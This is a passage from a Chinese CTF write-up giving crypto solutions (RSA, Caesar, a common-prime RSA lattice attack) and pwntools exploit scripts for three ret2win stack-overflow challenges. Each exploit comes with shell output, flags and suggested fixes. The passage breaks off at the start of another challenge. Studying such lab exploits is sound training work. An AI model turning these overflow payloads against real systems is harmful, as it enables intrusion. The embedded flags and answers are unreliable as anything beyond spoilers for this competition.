flag = raw.decode()

print(flag)
```

```shell
XSWCTF{The_First_Flag_Yor_You}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
XSWCTF{The_First_Flag_Yor_You}
```

---

#### 补充解法

这道题目的RSA过于标准了，其实也可以用在线网站去秒了

这样只用计算q就可以了，不用自己写脚本

不过这个脚本也很简单，直接当模板用就可以了

```html
https://tools.qsnctf.com/crypto/rsa_factordb
```



### 凯撒大帝的秘密【新生专属】（probie）

#### 题目介绍

> **Author:** ni_ni
> **Difficulty:** Easy
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A0 禁止</summary><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>以任何方式借助 AI 参与分析、编写或调试解题相关内容</details>
>
> 凯撒大帝留下了一段神秘的密文，据说其中隐藏着通往密码学世界的第一把钥匙。你能破解这段密文，找到隐藏的 flag 吗？
>
> ```shell
> EZDJAM{d31jvt3_a0_jyfwa0}
> ```

---

#### 解题过程

##### 1. 分析题目

凯撒**EZDJAM{d31jvt3_a0_jyfwa0}**即可

##### 2. 编写脚本

```python
import string

def caesar(s, shift):
    shift %= 26
    tab = str.maketrans(
        string.ascii_lowercase + string.ascii_uppercase,
        string.ascii_lowercase[shift:] + string.ascii_lowercase[:shift] +
        string.ascii_uppercase[shift:] + string.ascii_uppercase[:shift]
    )
    return s.translate(tab)

for i in range(-10, 10 + 1):
    print(caesar("EZDJAM{d31jvt3_a0_jyfwa0}", i))
```

```shell
XSWCTF{w31com3_t0_crypt0}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
XSWCTF{w31com3_t0_crypt0}
```

---

#### 补充解法

这题其实用**随波逐流的CTF编码工具**可以直接秒掉



### 更“普通”的RSA（probie）

#### 题目介绍

> **Author:** Baymax
> **Difficulty:** Hard
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A2 不受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许不受限制地使用各类 AI 工具<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>无额外禁止行为（仍须遵守本次比赛的其他全部规则）</details>
>
> Luo发现了一种新攻击，是什么呢？
>
> 下载附件

---

#### 解题过程

##### 1. 查看题目

```python
# -*- coding: utf-8 -*-
from Crypto.Util.number import getPrime, isPrime, getRandomNBitInteger, bytes_to_long, inverse
from math import gcd

FLAG = open("flag.txt", "rb").read()

def gen_prime(nbits, gbits):
    alpha = nbits // 2 - gbits
    g = getPrime(gbits)
    while True:
        a = getRandomNBitInteger(alpha)
        p = 2 * g * a + 1
        if not isPrime(p):
            continue
        while True:
            b = getRandomNBitInteger(alpha)
            q = 2 * g * b + 1
            h = 2 * g * a * b + a + b
            if isPrime(q) and isPrime(h) and gcd(a, b) == 1:
                break
        break
    return g, a, b, p, q

g, a, b, p, q = gen_prime(1024, 410)
N = p * q
lam = 2 * g * a * b               # lcm(p-1, q-1)

d = getRandomNBitInteger(182) | 1
e = inverse(d, lam)

m = bytes_to_long(FLAG)
c = pow(m, e, N)

print(f"N = {N}")
print(f"e = {e}")
print(f"c = {c}")

# N = 137086258855164614384356975305504412111730115455224247923946455409228331791959792680459601255443814209951886893005551114308483664488308253927922887898761299957112826502530930412947804235988761283850978168364837841897712803965313923814746288705493228881528377397487351934590505324317060760204001833771520564027
# e = 12397955113625912727388355466655853190980776313895074388335886634691890528157201812416356624424048192061106276305668995950093658061591822126459525729189333959948522025653795379294114307
# c = 116123838913439561681924138541846432237730006447898349472234608987479665051166827723083523754758710492458830961325701011232288458869511891228548826828193980723156687086533957110475796248010419438312473208140556707447253642136185285173132024156387038970521617800351937644218983980026029044286089965949131903903
```

**分析**

- 这是这是RSA的一种很重要的变种，共素数RSA (Common Prime RSA)

- 以下附上CPRSA的解题模板和学习资料

  ```shell
  https://hasegawaazusa.github.io/common-prime-rsa.html
  ```

##### 2. 编写脚本

这题是A2，我们只要基本了解一下题目就够了

接下来是AI脚本一把梭

```python
# -*- coding: utf-8 -*-
"""
Common Prime RSA 小私钥攻击
N = (2ga+1)(2gb+1),  ed ≡ 1 (mod lcm(p-1,q-1)=2gab)
攻击：Mumtaz-Luo 三变量方程 + Jochemsz-May 格（Zheng 2024 修正参数 s=3, t=0）
运行：bash run.sh    或    sage solve.py
"""
import time
from sage.all import *

# ---------------- 题目数据 ----------------
N = ZZ(137086258855164614384356975305504412111730115455224247923946455409228331791959792680459601255443814209951886893005551114308483664488308253927922887898761299957112826502530930412947804235988761283850978168364837841897712803965313923814746288705493228881528377397487351934590505324317060760204001833771520564027)
e = ZZ(12397955113625912727388355466655853190980776313895074388335886634691890528157201812416356624424048192061106276305668995950093658061591822126459525729189333959948522025653795379294114307)
C = ZZ(116123838913439561681924138541846432237730006447898349472234608987479665051166827723083523754758710492458830961325701011232288458869511891228548826828193980723156687086533957110475796248010419438312473208140556707447253642136185285173132024156387038970521617800351937644218983980026029044286089965949131903903)

# ---------------- 1. 三变量整数多项式 ----------------
# 由 (ed-1+ak)(ed-1+bk) = abk^2 * N 展开得到 f(d, ak, bk) = 0
X1 = ZZ(2) ** 182            # d 上界（182 bit）
X2 = ZZ(2) ** 284            # ak 上界（a 102 bit，k < d）
X3 = ZZ(2) ** 284            # bk 上界

PR = PolynomialRing(ZZ, names=('x1', 'x2', 'x3'))
x1, x2, x3 = PR.gens()
f = 1 - 2 * e * x1 + e ** 2 * x1 ** 2 - x2 - x3 + e * x1 * x2 + e * x1 * x3 + (1 - N) * x2 * x3

# X∞ = f(x1*X1, x2*X2, x3*X3) 的最大项
Xinf = max(ZZ(1), 2 * e * X1, e ** 2 * X1 ** 2, X2, X3,
           e * X1 * X2, e * X1 * X3, (N - 1) * X2 * X3)
print("[*] N bits =", N.nbits(), ", e bits =", e.nbits(), ", X∞ bits =", Xinf.nbits())

# ---------------- 2. 构造格（Jochemsz-May 策略） ----------------
s, t = 3, 0
A, B = 2 * (s - 1) + t, s - 1

# S: 0<=i2<=s-1, 0<=i3<=s-1, 0<=i1<=2(s-1)-i2-i3+t
S = [(i1, i2, i3)
     for i2 in range(s)
     for i3 in range(s)
     for i1 in range(2 * (s - 1) - i2 - i3 + t + 1)]
# M: 0<=i2<=s, 0<=i3<=s, 0<=i1<=2s-i2-i3+t
M = [(i1, i2, i3)
     for i2 in range(s + 1)
     for i3 in range(s + 1)
     for i1 in range(2 * s - i2 - i3 + t + 1)]
S = set(S)
print("[*] |S| =", len(S), ", |M| =", len(M))

R = Xinf * X1 ** A * (X2 * X3) ** B
Mlist = sorted(M)
Midx = {m: i for i, m in enumerate(Mlist)}

rows = []
# 2.1 f 移位多项式（i ∈ S）
for (i1, i2, i3) in sorted(S):
    g = f * x1 ** i1 * x2 ** i2 * x3 ** i3 \
        * X1 ** (A - i1) * X2 ** (B - i2) * X3 ** (B - i3)
    rows.append(g(x1 * X1, x2 * X2, x3 * X3))
# 2.2 R 移位多项式（i ∈ M\S）
for (i1, i2, i3) in Mlist:
    if (i1, i2, i3) in S:
        continue
    g = R * x1 ** i1 * x2 ** i2 * x3 ** i3
    rows.append(g(x1 * X1, x2 * X2, x3 * X3))

Mat = Matrix(ZZ, len(rows), len(Mlist))
for r, g in enumerate(rows):
    for m, cf in g.dict().items():
        Mat[r, Midx[tuple(int(z) for z in m)]] += cf

t0 = time.time()
L = Mat.LLL()
print("[*] 格维数 =", Mat.nrows(), ", LLL 用时 %.1fs" % (time.time() - t0))

# ---------------- 3. 还原整数多项式 ----------------
polys = []
for r in range(min(6, L.nrows())):
    v = L[r]
    h = PR(0)
    for idx, m in enumerate(Mlist):
        val = v[idx]
        if val:
            sc = X1 ** m[0] * X2 ** m[1] * X3 ** m[2]
            h += ZZ(val // sc) * x1 ** m[0] * x2 ** m[1] * x3 ** m[2]
    polys.append(h)

# ---------------- 4. 解方程组，恢复 (d, ak, bk) ----------------
FQ = PolynomialRing(QQ, names=('x1', 'x2', 'x3'))
q1, q2, q3 = FQ.gens()
I = FQ.ideal([FQ(f)] + [FQ(h) for h in polys[:3]])
t0 = time.time()
V = I.variety(ring=QQ)
print("[*] variety 用时 %.1fs，共 %d 组解" % (time.time() - t0, len(V)))

# ---------------- 5. 由根分解 N 并解密 ----------------
for sol in V:
    if not all(v in sol for v in (q1, q2, q3)):
        continue
    d, y, z = ZZ(sol[q1]), ZZ(sol[q2]), ZZ(sol[q3])
    if d <= 0 or y <= 0 or z <= 0:
        continue
    k = gcd(y, z)                       # gcd(a,b)=1 ⇒ k = gcd(ak, bk)
    a, b = y // k, z // k
    if (e * d - 1) % (2 * a * b * k) != 0:
        continue
    g = (e * d - 1) // (2 * a * b * k)
    p, q = 2 * g * a + 1, 2 * g * b + 1
    if p * q != N:
        continue

    print("[+] d =", d)
    print("[+] k =", k)
    print("[+] a =", a)
    print("[+] b =", b)
    print("[+] g =", g)
    print("[+] p =", p)
    print("[+] q =", q)

    lam = 2 * g * a * b                 # lcm(p-1, q-1)
    dd = inverse_mod(e, lam)
    assert dd == d
    m = power_mod(C, dd, N)
    flag = int(m).to_bytes((int(m).bit_length() + 7) // 8, 'big')
    print("[+] flag =", flag.decode(errors='replace'))
    break
```

**分析**

- 对了这题要下载并使用sage

```shell
sage exp.py
```

```shell
XSWCTF{c0mm0n_pr1me_rS4_w1th_Mumtaz_lu0_att4ck}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
XSWCTF{c0mm0n_pr1me_rS4_w1th_Mumtaz_lu0_att4ck}
```



## Pwn



### 网络波动【新生专属】（probie）

#### 题目介绍

> **Author:** fuguang
> **Difficulty:** Easy
>
> <details open="" style="box-sizing: border-box; margin-bottom: 0px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A0 禁止</summary><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>以任何方式借助 AI 参与分析、编写或调试解题相关内容</details>
>
> 下载附件
>
> 本题为容器题目，解题需开启容器实例
>
> 容器默认有效期为 120 分钟

---

#### 解题过程

##### 1. 查看保护

```shell
checksec pwn
```

```shell
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

**分析**

- Linux64位小端序
- NX
- SHSTK
- IBT
- 重点是没有PIE，没有Canary

##### 2. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[56]; // [rsp+0h] [rbp-40h] BYREF
  char v5[8]; // [rsp+38h] [rbp-8h] BYREF

  setvbuf(stdin, 0, 2, 0);
  setvbuf(stdout, 0, 2, 0);
  read(0, buf, 0x80u);
  if ( strncmp(v5, "kale", 4u) )
  {
    puts(&s);
    exit(0);
  }
  if ( strstr(buf, "kale") )
  {
    puts(&byte_40201B);
    exit(0);
  }
  return 0;
}
```

```c
int win()
{
  return system("/bin/sh");
}
```

**分析**

- **栈溢出ret2win**
- 前提要到达return 0
- 需要**覆盖v5为kale**
- 然后**用\x00绕过strstr()**
- 注意栈对齐
- 题目一开始没有这么简单的，后来好像是远程打不通，所以出题人临时修题，修成这么简单了

##### 3. 数据搜集

```assembly
.text:00000000004011F6 ; int win()
.text:00000000004011F6                 public win
.text:00000000004011F6 win             proc near
```

```shell
ropper -f pwn --search "ret;"
```

```assembly
0x000000000040101a: ret;
```

##### 4. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("127.0.0.1", 13904)
# r = process(["./pwn"])

# elf = ELF("./pwn")
# rop = ROP([elf])

# gdb.attach(r, """
# b *
# """)

ret_elf_addr = 0x40101a

backdoor_elf_addr = 0x4011F6

payload = b"\x00"
payload += cyclic(0x38 - 0x1)
payload += b"kale"
payload += b"a" * (0x40 - (0x38 + 0x4))
payload += p64(0xdeadbeef)
payload += p64(ret_elf_addr)
payload += p64(backdoor_elf_addr)
r.send(payload)

r.interactive()
r.close()
```

```shell
[*] Switching to interactive mode
cat /flag
flag{e791b976-e562-43ed-9469-4e1ee7e6345a}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{e791b976-e562-43ed-9469-4e1ee7e6345a}
```

---

#### 漏洞原理

**1. read过读造成的栈溢出**

**2. 内存位置分配不合理造成的变量覆盖**

**3. 没有对\x00等敏感输入进行过滤**

---

#### 漏洞修复

**1. 严格控制读取长度，或改用`sizeof(buf)`，或改用`fgets`等边界明晰的输入函数**

**2. 检查变量覆盖的存在性**

**3. 换用更安全的输入方式或者封装read对输入的敏感内容进行过滤**



### Floater Calculator（probie）

#### 题目介绍

> **Author:** c_lby
> **Difficulty:** Easy
>
> <details style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A0 禁止</summary><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>以任何方式借助 AI 参与分析、编写或调试解题相关内容</details>
>
> 一个只会做除法的浮点数计算器,顺便还带了记事本功能。
>
> 什么叫记事本长度由计算器决定啊？

---

#### 解题过程

##### 1. 查看保护

```shell
checksec pwn
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/Floater Calculator/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

**分析**

- Linux64
- 无PIE
- 无Canary

##### 2. 分析源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  float v4; // [rsp+8h] [rbp-8h] BYREF
  float v5; // [rsp+Ch] [rbp-4h] BYREF

  setvbuf(stdout, 0, 2, 0);
  setvbuf(stdin, 0, 2, 0);
  puts("Floater Calculator");
  printf("> ");
  __isoc99_scanf("%f", &v5);
  printf("> ");
  __isoc99_scanf("%f", &v4);
  if ( v5 < 0.0 || v4 < 0.0 || v5 > 10.0 || v4 > 10.0 )
  {
    puts("No Hack");
    exit(1);
  }
  if ( !(unsigned int)checkDecimalPlaces(*(double *)_mm_cvtsi32_si128(LODWORD(v5)).m128i_i64) )
  {
    v5 = 1.0;
    v4 = 1.0;
  }
  n = (int)(float)(v5 / v4);
  backdoor();
  return 0;
}
```

```c
_BOOL8 __fastcall checkDecimalPlaces(float a1)
{
  char s[72]; // [rsp+10h] [rbp-50h] BYREF
  char *v3; // [rsp+58h] [rbp-8h]

  snprintf(s, 0x40u, "%g", a1);
  v3 = strchr(s, 46);
  return !v3 || strlen(v3 + 1) <= 1;
}
```

```C
ssize_t backdoor()
{
  ssize_t result; // rax
  _QWORD buf[128]; // [rsp+0h] [rbp-400h] BYREF

  memset(buf, 0, sizeof(buf));
  result = (unsigned int)n;
  if ( n )
  {
    puts("Create note");
    printf("> ");
    return read(0, buf, n);
  }
  return result;
}
```

```C
int win()
{
  return system("/bin/sh");
}
```

**分析**

- 题先获取两个[0,10]的浮点数v5和v4
- 然后限制v5的小数位数
- 以n = v5 / v4作为backdoor()中read()的读取长度
- 我们需要制造栈溢出，所以这个n要大于0x400很多
- 题目没有校验v4的小数位数，我们可以将v4设置得很小，这样n就会很大
- 注意栈对齐
- 开始干活吧

##### 3. 数据搜集

```assembly
.text:0000000000401256 ; int win()
.text:0000000000401256                 public win
.text:0000000000401256 win             proc near
```

```shell
ropper -f pwn --search "ret;"
```

```assembly
0x000000000040101a: ret;
```

##### 4. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("127.0.0.1", 14327)
# r = process(["./pwn"])

# elf = ELF("./pwn")
# rop = ROP([elf])

# gdb.attach(r, """
# b *
# """)

ret_elf_addr = 0x40101a

backdoor_elf_addr = 0x401256

payload = b"10"
r.sendlineafter(b"> ", payload)

sleep(2)

payload = b"0.001"
r.sendlineafter(b"> ", payload)

sleep(2)

payload = cyclic(0x400)
payload += p64(0xdeadbeef)
payload += p64(ret_elf_addr)
payload += p64(backdoor_elf_addr)
r.sendafter(b"Create note\n> ", payload)

r.interactive()
r.close()
```

```shell
[*] Switching to interactive mode
cat /flag
XSWCTF{2f115057-84a0-4e67-aa99-2fd8ad7c3a97}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
XSWCTF{2f115057-84a0-4e67-aa99-2fd8ad7c3a97}
```

---

#### 漏洞原理

**没有校验v4小数部分造成的栈溢出**

---

#### 漏洞修复

**增加v4小数位数的校验逻辑**



### F1 player（probie）

#### 题目介绍

> **Author:** AlexD
> **Difficulty:** Medium
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> 一个F1的赛车手想要拿下冠军，你能帮帮他吗？

---

#### 解题过程

##### 1. 查看保护

```shell
checksec pwn
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/F1 player/pwn'
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

**分析**

- Linux64
- 无PIE
- 无Canary
- 无RELRO

##### 2. 查看源码

```c
__int64 __fastcall main(int a1, char **a2, char **a3)
{
  __int64 v3; // rdx
  __int64 v4; // rcx
  __int64 v5; // r8
  __int64 v6; // rdx
  __int64 v7; // rcx
  __int64 v8; // r8
  _OWORD v10[2]; // [rsp+0h] [rbp-38h] BYREF
  __int16 v11; // [rsp+20h] [rbp-18h]

  v10[0] = _mm_load_si128((const __m128i *)&xmmword_402540);
  v11 = 10;
  v10[1] = _mm_load_si128((const __m128i *)&xmmword_402550);
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stdin, 0, 2, 0);
  write(1, v10, 0x21u);
  sub_401250(1, v10, v3, v4, v5);
  sub_401830(1, v10, v6, v7, v8);
  return 0;
}
```

```c
int sub_401250()
{
  __int64 v0; // rbx
  int result; // eax
  __int64 v2; // rbx
  __int64 v3; // rbp
  _BYTE v4[44]; // [rsp+Ch] [rbp-2Ch]

  v0 = 0;
  write(1, "Tell me your name> ", 0x13u);
  while ( 1 )
  {
    result = getc(stdin);
    if ( result == 10 || result == -1 )
      break;
    v4[v0++] = result;
    if ( v0 == 3 )
    {
      LODWORD(v0) = 3;
      break;
    }
  }
  dword_404094 = 0;
  v4[(unsigned int)v0] = 0;
  v2 = 0;
  while ( 1 )
  {
    v3 = (unsigned __int8)v4[v2];
    if ( !(_BYTE)v3 )
      break;
    byte_404098[v2++] = (*__ctype_toupper_loc())[v3];
    result = v2;
    dword_404094 = v2;
    if ( v2 == 3 )
    {
      LODWORD(v2) = 3;
      break;
    }
  }
  byte_404098[(int)v2] = 0;
  return result;
}
```

```c
ssize_t sub_401830()
{
  int v1; // eax
  int v2; // [rsp+Ch] [rbp-3Ch] BYREF
  _BYTE buf[56]; // [rsp+10h] [rbp-38h] BYREF

  dword_404090 = 1;
  xmmword_404080 = (__int128)_mm_load_si128((const __m128i *)&xmmword_402530);
  printf("[*] Welcome, %s! Your F1 journey begins.\n", byte_404098);
  puts("[*] Train hard, win races, become World Champion!");
  while ( 1 )
  {
    sub_401320();
    __isoc23_scanf("%d", &v2);
    switch ( v2 )
    {
      case 1:
        sub_401480();
        break;
      case 2:
        sub_401530();
        break;
      case 3:
        v1 = DWORD2(xmmword_404080) + 30;
        if ( DWORD2(xmmword_404080) + 30 > 100 )
          v1 = 100;
        DWORD2(xmmword_404080) = v1;
        puts("Pit stop complete. Energy recovered.");
        break;
      case 4:
        sub_401620();
        break;
      case 5:
        sub_401780();
        break;
      case 6:
        sub_4013D0();
        break;
      case 7:
        write(1, "Setup data> ", 0xCu);
        return read(0, buf, 0x20u);
      default:
        puts("Invalid choice!");
        break;
    }
  }
}
```

```c
int sub_401620()
{
  int result; // eax
  int v1; // eax
  int v2; // edx
  int v3; // [rsp+8h] [rbp-20h] BYREF
  int v4; // [rsp+Ch] [rbp-1Ch] BYREF
  _QWORD v5[3]; // [rsp+10h] [rbp-18h]

  puts("");
  puts("--- Parts Shop ---");
  puts("1. Turbo Boost  - 10 pts each");
  puts("2. Aero Kit     - 20 pts each");
  puts("3. Power Engine - 50 pts each");
  printf("Part> ");
  result = __isoc23_scanf("%d", &v3);
  if ( result == 1 )
  {
    printf("Quantity> ");
    result = __isoc23_scanf("%d", &v4);
    if ( result == 1 )
    {
      v5[0] = 0xA00000000LL;
      v5[1] = 0x3200000014LL;
      if ( (unsigned int)(v3 - 1) > 2 )
      {
        return puts("Invalid part!");
      }
      else if ( v4 <= 0 )
      {
        return puts("Invalid quantity!");
      }
      else
      {
        v1 = v4 * *((_DWORD *)v5 + v3);
        v2 = HIDWORD(xmmword_404080);
        if ( SHIDWORD(xmmword_404080) < v1 )
        {
          return puts("Not enough points!");
        }
        else
        {
          HIDWORD(xmmword_404080) -= v1;
          LODWORD(xmmword_404080) = xmmword_404080 + 5 * v4;
          return printf("Upgraded! Speed: %d, Points: %d\n", (_DWORD)xmmword_404080, v2 - v1);
        }
      }
    }
  }
  return result;
}
```

```c
int sub_401780()
{
  int v0; // ebx
  char v2[72]; // [rsp-48h] [rbp-48h] BYREF

  if ( (int)xmmword_404080 <= 99 )
    return puts("Need at least 100 speed to access telemetry!");
  v0 = (int)xmmword_404080 / 100;
  printf("Downloading %d bytes of telemetry data...\n", (int)xmmword_404080 / 100);
  printf("Data> ");
  read(0, v2, v0);
  return printf("Telemetry received: %s\n", v2);
}
```

```c
int sub_4013D0()
{
  puts("");
  puts("--- Driver Status ---");
  printf("Name:   %s\n", byte_404098);
  printf("Level:  %d\n", dword_404090);
  printf("Speed:  %d\n", (_DWORD)xmmword_404080);
  printf("Skill:  %d\n", DWORD1(xmmword_404080));
  printf("Energy: %d\n", DWORD2(xmmword_404080));
  printf("Points: %d\n", HIDWORD(xmmword_404080));
  return puts("---------------------");
}
```

**分析**

- 这道题目很有意思啊，就喜欢这种简单的游戏题
- **sub_401250**是游戏初始化，**sub_401830**是游戏菜单（这里就没给函数改名了）
- 菜单分为**训练、比赛、休息、Telemetry、买车、状态、退出**
- 属性分为**速度、技术、体力、积分、等级、体力**
- 训练**增加速度**（增加的数量与等级挂钩）
- 比赛**增加等级**
- 休息**恢复体力**
- Telemetry存在栈溢出**read(0, buf, speed / 100);**
- 那么我们的思路就是增加速度，然后栈溢出ret2win
- 注意栈对齐
- 开始干活吧

##### 3. 数据搜集

```assembly
.text:0000000000401230                 lea     rdi, aBinSh     ; "/bin/sh"
.text:0000000000401237                 jmp     _system
```

```shell
ropper -f pwn --search "ret;"
```

```assembly
0x0000000000401016: ret;
```

##### 4. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("127.0.0.1", 4392)
# r = process(["./pwn"])

# elf = ELF("./pwn")
# rop = ROP([elf])

# gdb.attach(r, """
# b *
# """)

ret_elf_addr = 0x401016

backdoor_elf_addr = 0x401230

payload = b"pro"
r.sendlineafter(b"Tell me your name> ", payload)

def choice(n):
    r.sendlineafter(b"Choice> ", str(n).encode())

def train(count=100):
    choice(1)
    r.sendlineafter(b"Training reps (1-100): ", str(count).encode())

def race():
    choice(2)

def rest():
    choice(3)

for _ in range(3):
    train()
    race()

for _ in range(4):
    rest()
    train()
    race()

rest()
train()
train()

payload = cyclic(0x40)
payload += p64(0xdeadbeef)
payload += p64(ret_elf_addr)
payload += p64(backdoor_elf_addr)

choice(5)
r.sendafter(b"Data> ", payload)

r.interactive()
r.close()
```

```shell
[*] Switching to interactive mode
Telemetry received: aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaﾭ�
cat /flag
XSWCTF{02c11c9f-f12f-4d1d-98ad-74123c489af6}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
XSWCTF{02c11c9f-f12f-4d1d-98ad-74123c489af6}
```

---

#### 漏洞原理

**buf 长度太小造成的栈溢出**

---

#### 漏洞修复

**可以给 buf 对于 speed 动态分配内存**

**或者直接用 .bss 段存**



### 便笺（probie）

#### 题目介绍

> **Author:** fuguang
> **Difficulty:** Hard
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A2 不受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许不受限制地使用各类 AI 工具<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>无额外禁止行为（仍须遵守本次比赛的其他全部规则）</details>
>
> 一个小小的便笺程序：随手记几行字，想不起来的时候就翻出来看看。
